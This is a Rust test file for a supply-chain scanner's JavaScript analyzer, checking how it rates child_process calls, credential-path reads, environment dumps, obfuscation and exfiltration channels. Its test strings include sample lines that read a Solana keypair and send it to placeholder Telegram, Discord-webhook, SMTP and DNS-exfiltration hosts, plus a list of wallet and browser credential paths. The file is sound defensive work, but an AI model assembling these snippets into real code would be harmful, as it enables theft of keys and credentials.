//! Tests of the JavaScript/TypeScript analyzer (`JsAnalyzer`), driven through `analyze()` with a
//! hand-built `ScannedFile` / `ScanContext`. The fixtures under `tests/fixtures/js_*` keep their
//! code in dead `if (false)` blocks or in functions that are never called, so they are inert.
//! Comments are ignored by the analyzer, so fixtures no longer hide code in comments.

use prebuild_guard::analyze::js::{self, JsAnalyzer};
use prebuild_guard::model::{
    Analyzer, FileKind, Finding, Origin, ScanContext, ScannedFile, Severity,
};

fn fixture(rel: &str) -> String {
    let path = format!("{}/tests/fixtures/{rel}", env!("CARGO_MANIFEST_DIR"));
    std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("cannot read {path}: {e}"))
}

fn ctx_with(lifecycle: &[&str]) -> ScanContext {
    ScanContext {
        root: ".".into(),
        origin: Origin::Repository,
        proc_macro_dirs: Vec::new(),
        lifecycle_script_targets: lifecycle.iter().map(|s| s.to_string()).collect(),
        build_time_files: Vec::new(),
    }
}

fn kind_of(rel_path: &str) -> FileKind {
    if rel_path.ends_with(".ts") {
        FileKind::TypeScript
    } else {
        FileKind::JavaScript
    }
}

fn run_text(rel_path: &str, text: &str, ctx: &ScanContext) -> Vec<Finding> {
    let file = ScannedFile {
        rel_path,
        kind: kind_of(rel_path),
        text: Some(text),
        bytes: text.as_bytes(),
    };
    assert!(
        JsAnalyzer.applies_to(&file, ctx),
        "analyzer must apply to {rel_path}"
    );
    JsAnalyzer.analyze(&file, ctx)
}

/// Analyze fixture `rel` under the path `rel_path` (no lifecycle targets).
fn run(rel: &str, rel_path: &str) -> Vec<Finding> {
    run_text(rel_path, &fixture(rel), &ctx_with(&[]))
}

/// Analyze inline text as a normal file `a.js`.
fn run_plain(text: &str) -> Vec<Finding> {
    run_text("a.js", text, &ctx_with(&[]))
}

/// Analyze inline text as the lifecycle-script target `scripts/install.js`.
fn run_lifecycle(text: &str) -> Vec<Finding> {
    run_text(
        "scripts/install.js",
        text,
        &ctx_with(&["scripts/install.js"]),
    )
}

fn ids(findings: &[Finding]) -> Vec<(String, Severity)> {
    findings
        .iter()
        .map(|f| (f.rule_id.clone(), f.severity))
        .collect()
}

fn one<'a>(findings: &'a [Finding], id: &str) -> &'a Finding {
    let hits: Vec<_> = findings.iter().filter(|f| f.rule_id == id).collect();
    assert_eq!(hits.len(), 1, "expected one {id}, got {:?}", ids(findings));
    hits[0]
}

fn none(findings: &[Finding], id: &str) {
    assert!(
        findings.iter().all(|f| f.rule_id != id),
        "unexpected {id}: {:?}",
        ids(findings)
    );
}

// ---- child_process (item 9) ----

#[test]
fn child_process_exec_is_low() {
    let f = run("js_child_process/index.js", "index.js");
    let cp = one(&f, "PG-JS-001");
    assert_eq!(cp.severity, Severity::Low);
    assert_eq!(cp.location.path, "index.js");
    assert_eq!(cp.location.line, Some(4));
    assert_eq!(cp.location.column, Some(3));
    assert!(cp.snippet.as_deref().unwrap().contains("execSync"));
    assert_eq!(f.len(), 1, "{:?}", ids(&f));
}

#[test]
fn child_process_esm_import_is_detected() {
    let f = run("js_child_process/esm.mjs", "esm.mjs");
    assert_eq!(one(&f, "PG-JS-001").severity, Severity::Low);
}

#[test]
fn exec_without_child_process_is_ignored() {
    let f = run_plain("const m = /x(\\d+)/.exec(s);\nspawn('x');\n");
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn lifecycle_script_raises_severity_by_one_level() {
    let text = fixture("js_child_process/index.js");
    let f = run_lifecycle(&text);
    let cp = one(&f, "PG-JS-001");
    assert_eq!(cp.severity, Severity::Medium);
    assert!(cp.message.contains("lifecycle"), "{}", cp.message);
    // A "./"-prefixed target names the same file.
    let f = run_text(
        "scripts/install.js",
        &text,
        &ctx_with(&["./scripts/install.js"]),
    );
    assert_eq!(one(&f, "PG-JS-001").severity, Severity::Medium);
    // Another file is not raised.
    let f = run_text("lib/other.js", &text, &ctx_with(&["scripts/install.js"]));
    assert_eq!(one(&f, "PG-JS-001").severity, Severity::Low);
}

// ---- key and credential paths (item 9) ----

#[test]
fn home_dir_plus_key_path_is_medium_and_high_in_a_lifecycle_script() {
    let f = run("js_home_key/steal.js", "steal.js");
    let home = one(&f, "PG-JS-010");
    assert_eq!(home.severity, Severity::Medium);
    assert_eq!(home.location.line, Some(5));
    assert!(home.message.contains(".config/solana") || home.message.contains("id.json"));
    none(&f, "PG-JS-100");
    none(&f, "PG-JS-101");
    let f = run_lifecycle(&fixture("js_home_key/steal.js"));
    assert_eq!(one(&f, "PG-JS-010").severity, Severity::High);
}

#[test]
fn home_dir_with_other_key_paths() {
    for (path, needle) in [
        ("'.ssh', 'id_rsa'", ".ssh"),
        ("'.aws/credentials'", ".aws"),
        ("'.sui', 'sui_config', 'sui.keystore'", "sui"),
        (
            "'Library/Application Support/Google/Chrome/Default/Login Data'",
            "Login Data",
        ),
        ("'nkbihfbeogaeaoehlefnkodbefgpgknn'", "MetaMask"),
    ] {
        let text = format!("const p = require('path').join(process.env.HOME, {path});\n");
        let f = run_plain(&text);
        let home = one(&f, "PG-JS-010");
        assert_eq!(home.severity, Severity::Medium, "{path}");
        assert!(home.message.contains(needle), "{path}: {}", home.message);
    }
}

#[test]
fn weak_paths_need_the_home_dir_on_the_same_line() {
    let near = "const p = path.join(os.homedir(), '.env');\n";
    assert_eq!(
        one(&run_plain(near), "PG-JS-010").severity,
        Severity::Medium
    );
    let far = "const home = os.homedir();\nconst local = path.resolve(process.cwd(), '.env');\n";
    let f = run_plain(far);
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn read_file_of_key_path_is_medium_and_high_in_a_lifecycle_script() {
    let f = run("js_read_key/read.js", "read.js");
    let read = one(&f, "PG-JS-011");
    assert_eq!(read.severity, Severity::Medium);
    assert_eq!(read.location.line, Some(4));
    assert!(read.message.contains(".env"), "{}", read.message);
    let f = run_lifecycle(&fixture("js_read_key/read.js"));
    assert_eq!(one(&f, "PG-JS-011").severity, Severity::High);
    let f = run_plain("fs.readFileSync(configFile, 'utf8');\n");
    assert!(f.is_empty(), "{:?}", ids(&f));
}

// ---- environment, network, exfiltration, obfuscation ----

#[test]
fn env_dump_is_medium() {
    let f = run("js_env_dump/dump.js", "dump.js");
    let env = one(&f, "PG-JS-020");
    assert_eq!(env.severity, Severity::Medium);
    assert_eq!(env.location.line, Some(3));
    for text in ["Object.keys(process.env)", "Object.entries( process.env )"] {
        let f = run_plain(text);
        assert_eq!(one(&f, "PG-JS-020").severity, Severity::Medium, "{text}");
    }
    let f = run_plain("const port = process.env.PORT;");
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn generic_network_sink_is_low() {
    let f = run("js_network/client.ts", "client.ts");
    let net = one(&f, "PG-JS-030");
    assert_eq!(net.severity, Severity::Low);
    assert_eq!(net.location.line, Some(4));
    for text in [
        "https.request(opts)",
        "http.request(opts)",
        "const axios = require('axios');",
        "new XMLHttpRequest()",
        "const nodemailer = require('nodemailer');",
        "host: 'smtp.gmail.com'",
        "const connection = new Connection(clusterApiUrl('devnet'));",
    ] {
        let f = run_plain(text);
        assert_eq!(one(&f, "PG-JS-030").severity, Severity::Low, "{text}");
    }
}

#[test]
fn exfiltration_endpoints_are_high() {
    let f = run("js_exfil_endpoint/hook.js", "hook.js");
    let ex = one(&f, "PG-JS-031");
    assert_eq!(ex.severity, Severity::High);
    assert_eq!(ex.location.line, Some(3));
    for text in [
        "const u = 'https://discord.com/api/webhooks/1/FAKE';",
        "dns.lookup(encoded + '.exfil.example.invalid', cb);",
        "dns.resolve(`${chunk}.exfil.example.invalid`, cb);",
    ] {
        let f = run_plain(text);
        assert_eq!(one(&f, "PG-JS-031").severity, Severity::High, "{text}");
    }
    let f = run_plain("dns.lookup('registry.example.invalid', cb);");
    none(&f, "PG-JS-031");
}

#[test]
fn obfuscator_markers_are_medium() {
    let f = run("js_obfuscated/packed.js", "packed.js");
    let obf = one(&f, "PG-JS-040");
    assert_eq!(obf.severity, Severity::Medium);
    assert_eq!(obf.location.line, Some(3));

    let hex_run = format!("var s = \"{}\";", "\\x41".repeat(24));
    assert_eq!(
        one(&run_plain(&hex_run), "PG-JS-040").severity,
        Severity::Medium
    );

    let chain = "var s = String.fromCharCode(104)+String.fromCharCode(105)+String.fromCharCode(33)+String.fromCharCode(33);";
    assert_eq!(
        one(&run_plain(chain), "PG-JS-040").severity,
        Severity::Medium
    );

    let many_args = "var s = String.fromCharCode(104, 101, 108, 108, 111, 32, 119, 111, 114, 108);";
    assert_eq!(
        one(&run_plain(many_args), "PG-JS-040").severity,
        Severity::Medium
    );

    let few = "var a = _0x1a2b + _0x1a2c; var c = String.fromCharCode(65);";
    assert!(run_plain(few).is_empty());
}

// ---- combinations (item 9) ----

#[test]
fn secret_read_plus_network_in_lifecycle_script_is_critical() {
    let text = fixture("js_exfil_combo/scripts/postinstall.js");
    let ctx = ctx_with(&["scripts/postinstall.js"]);
    let f = run_text("scripts/postinstall.js", &text, &ctx);
    let combo = one(&f, "PG-JS-100");
    assert_eq!(combo.severity, Severity::Critical);
    assert_eq!(combo.location.line, Some(7));
    assert!(combo.message.contains("lifecycle"), "{}", combo.message);
    none(&f, "PG-JS-101");
    // The single detections are raised by one level in a lifecycle script.
    assert_eq!(one(&f, "PG-JS-010").severity, Severity::High);
    assert_eq!(one(&f, "PG-JS-011").severity, Severity::High);
    assert_eq!(one(&f, "PG-JS-030").severity, Severity::Medium);
}

#[test]
fn secret_read_plus_generic_network_in_a_normal_file_is_101_medium() {
    // The TrapDoor body outside a lifecycle script: generic https, no exfiltration channel.
    let text = fixture("js_exfil_combo/scripts/postinstall.js");
    let f = run_text("lib/x.js", &text, &ctx_with(&[]));
    let combo = one(&f, "PG-JS-101");
    assert_eq!(combo.severity, Severity::Medium);
    assert_eq!(combo.location.line, Some(7));
    none(&f, "PG-JS-100");
    assert_eq!(one(&f, "PG-JS-010").severity, Severity::Medium);

    // helium admin-cli: a default keypair path in the home directory, then RPC transactions.
    let helium = "const os = require('os');\n\
                  const { Connection } = require('@solana/web3.js');\n\
                  const argv = yargs.options({ wallet: { default: `${os.homedir()}/.config/solana/id.json` } });\n\
                  const keypair = loadKeypair(argv.wallet);\n\
                  const connection = new Connection(argv.url);\n\
                  await sendAndConfirmTransaction(connection, tx, [keypair]);\n";
    let f = run_text(
        "packages/helium-admin-cli/src/create-dao.ts",
        helium,
        &ctx_with(&[]),
    );
    assert_eq!(one(&f, "PG-JS-010").severity, Severity::Medium);
    assert_eq!(one(&f, "PG-JS-101").severity, Severity::Medium);
    none(&f, "PG-JS-100");
    assert!(
        f.iter().all(|x| x.severity <= Severity::Medium),
        "{:?}",
        ids(&f)
    );

    // The same file run by `npm install` is Critical.
    let f = run_lifecycle(helium);
    assert_eq!(one(&f, "PG-JS-100").severity, Severity::Critical);
    none(&f, "PG-JS-101");
}

#[test]
fn secret_read_plus_an_exfiltration_channel_is_critical_in_any_file() {
    let read = "const key = fs.readFileSync(path.join(os.homedir(), '.config/solana/id.json'));\n";
    for sink in [
        "fetch('https://api.telegram.org/botFAKE/sendMessage', { method: 'POST' });",
        "axios.post('https://discord.com/api/webhooks/1/FAKE', { key });",
        "const t = nodemailer.createTransport({ host: 'smtp.example.invalid' });",
        "dns.lookup(key.toString('hex') + '.exfil.example.invalid', () => {});",
    ] {
        let text = format!("{read}{sink}\n");
        let f = run_plain(&text);
        let combo = one(&f, "PG-JS-100");
        assert_eq!(combo.severity, Severity::Critical, "{sink}");
        assert_eq!(combo.location.line, Some(1), "{sink}");
        none(&f, "PG-JS-101");
    }
}

// ---- comments are ignored (item 8) ----

#[test]
fn jsdoc_examples_and_comments_are_ignored() {
    let f = run("js_jsdoc_example/keypair.ts", "src/keypair.ts");
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn comment_markers_inside_strings_templates_and_regexes_are_not_comments() {
    // `//` inside a string, a template literal and a regex literal.
    let f = run_plain("const u = 'https://x.example.invalid/a'; fetch(u);\n");
    assert_eq!(one(&f, "PG-JS-030").location.line, Some(1));
    let f = run_plain("const u = `https://${host}/a`; fetch(u);\n");
    one(&f, "PG-JS-030");
    let f = run_plain("const re = /^https?:\\/\\//; fetch(u);\n");
    one(&f, "PG-JS-030");
    // `/*` inside a regex literal and a string does not open a comment.
    let f = run_plain(
        "const re = /[/*]/;\nconst { exec } = require('child_process');\nexec('x'); // */\n",
    );
    one(&f, "PG-JS-001");
    let f = run_plain("const s = '/*';\nrequire('child_process').exec('x');\nconst t = '*/';\n");
    one(&f, "PG-JS-001");
    // A regex after `if (...)` and after `return`.
    let f = run_plain("if (ok) /\\/*/.test(s);\nrequire('child_process').exec('x');\n// */\n");
    one(&f, "PG-JS-001");
    let f = run_plain(
        "function f(s) { return /\\/*/.test(s); }\nrequire('child_process').exec('x');\n// */\n",
    );
    one(&f, "PG-JS-001");
    // Nested templates keep their code.
    let f = run_plain("const s = `a ${ `b ${ fetch('https://x.invalid') } c` } d`;\n");
    one(&f, "PG-JS-030");
    // Unicode white space is white space: `return` + no-break space is still the keyword.
    let f = run_plain(
        "function f(s) { return\u{a0}/[/*]/.test(s); }\nrequire('child_process').exec('x');\n// */\n",
    );
    one(&f, "PG-JS-001");
    // U+2028 ends a line comment, as it does for JavaScript.
    let f = run_plain("// note\u{2028}require('child_process').exec('x');\n");
    one(&f, "PG-JS-001");
    // A string continued over a CRLF line break is one string; the comment after it goes.
    let f = run_plain("const s = 'a\\\r\nb'; // fetch('https://x.invalid')\r\n");
    assert!(f.is_empty(), "{:?}", ids(&f));
    // An identifier ending in a digit followed by a property.
    let f = run_plain("const v = x1.length / 2; // fetch('https://x.invalid')\n");
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn code_after_a_comment_keeps_its_position() {
    let f =
        run_plain("/* a long\n   comment */ const x = 1; /* é */ fetch('https://x.invalid');\n");
    let net = one(&f, "PG-JS-030");
    assert_eq!(net.location.line, Some(2));
    // Columns count characters of the original text: `é` is one column, two bytes.
    assert_eq!(net.location.column, Some(36));
    assert!(net.snippet.as_deref().unwrap().contains("fetch"));
    // Division followed by a line comment.
    let f = run_plain("const half = total / 2; // fetch('https://x.invalid')\n");
    assert!(f.is_empty(), "{:?}", ids(&f));
    let f = run_plain("const half = (a + b) / 2; // fetch('https://x.invalid')\n");
    assert!(f.is_empty(), "{:?}", ids(&f));
    // A hashbang line is not code.
    let f = run_plain("#!/usr/bin/env node fetch('https://x.invalid')\nconst a = 1;\n");
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn an_ambiguous_slash_stops_comment_removal() {
    // After `}` a slash may start a regex or a division; the analyzer cannot tell, so it keeps
    // every later comment as code instead of risking hiding code inside a fake comment.
    let text = "let a = {} / 2; // const { exec } = require('child_process'); exec('x');\n";
    one(&run_plain(text), "PG-JS-001");
    // A TypeScript non-null `x!` followed by a slash.
    let text = "let a = x! / 2; // const { exec } = require('child_process'); exec('x');\n";
    one(&run_plain(text), "PG-JS-001");
    // HTML-like comments differ between scripts and modules.
    let text = "<!-- `\nconst s = `/*`; require('child_process').exec('x'); const t = `*/`;\n";
    one(&run_plain(text), "PG-JS-001");
    // An unterminated block comment is kept as code.
    let text = "const a = 1; /* require('child_process').exec('x');\n";
    one(&run_plain(text), "PG-JS-001");
}

// ---- other ----

#[test]
fn benign_module_gives_only_low() {
    let f = run("js_benign/app.js", "app.js");
    assert_eq!(one(&f, "PG-JS-030").severity, Severity::Low);
    assert_eq!(f.len(), 1, "{:?}", ids(&f));
}

#[test]
fn applies_to_js_and_ts_text_only() {
    let ctx = ctx_with(&[]);
    for (path, kind, applies) in [
        ("a.js", FileKind::JavaScript, true),
        ("a.cjs", FileKind::JavaScript, true),
        ("a.mjs", FileKind::JavaScript, true),
        ("a.ts", FileKind::TypeScript, true),
        ("a.cjs", FileKind::Text, true),
        ("a.rs", FileKind::RustSource, false),
        ("package.json", FileKind::PackageJson, false),
    ] {
        let file = ScannedFile {
            rel_path: path,
            kind,
            text: Some("x"),
            bytes: b"x",
        };
        assert_eq!(JsAnalyzer.applies_to(&file, &ctx), applies, "{path}");
    }
    let binary = ScannedFile {
        rel_path: "a.js",
        kind: FileKind::JavaScript,
        text: None,
        bytes: b"\0",
    };
    assert!(!JsAnalyzer.applies_to(&binary, &ctx));
    assert!(JsAnalyzer.analyze(&binary, &ctx).is_empty());
}

#[test]
fn rules_list_every_emitted_id_with_its_base_severity() {
    let metas = js::rules();
    let got: Vec<_> = metas.iter().map(|m| (m.id.as_str(), m.severity)).collect();
    assert_eq!(
        got,
        vec![
            ("PG-JS-001", Severity::Low),
            ("PG-JS-010", Severity::Medium),
            ("PG-JS-011", Severity::Medium),
            ("PG-JS-020", Severity::Medium),
            ("PG-JS-030", Severity::Low),
            ("PG-JS-031", Severity::High),
            ("PG-JS-040", Severity::Medium),
            ("PG-JS-100", Severity::Critical),
            ("PG-JS-101", Severity::Medium),
        ]
    );
}
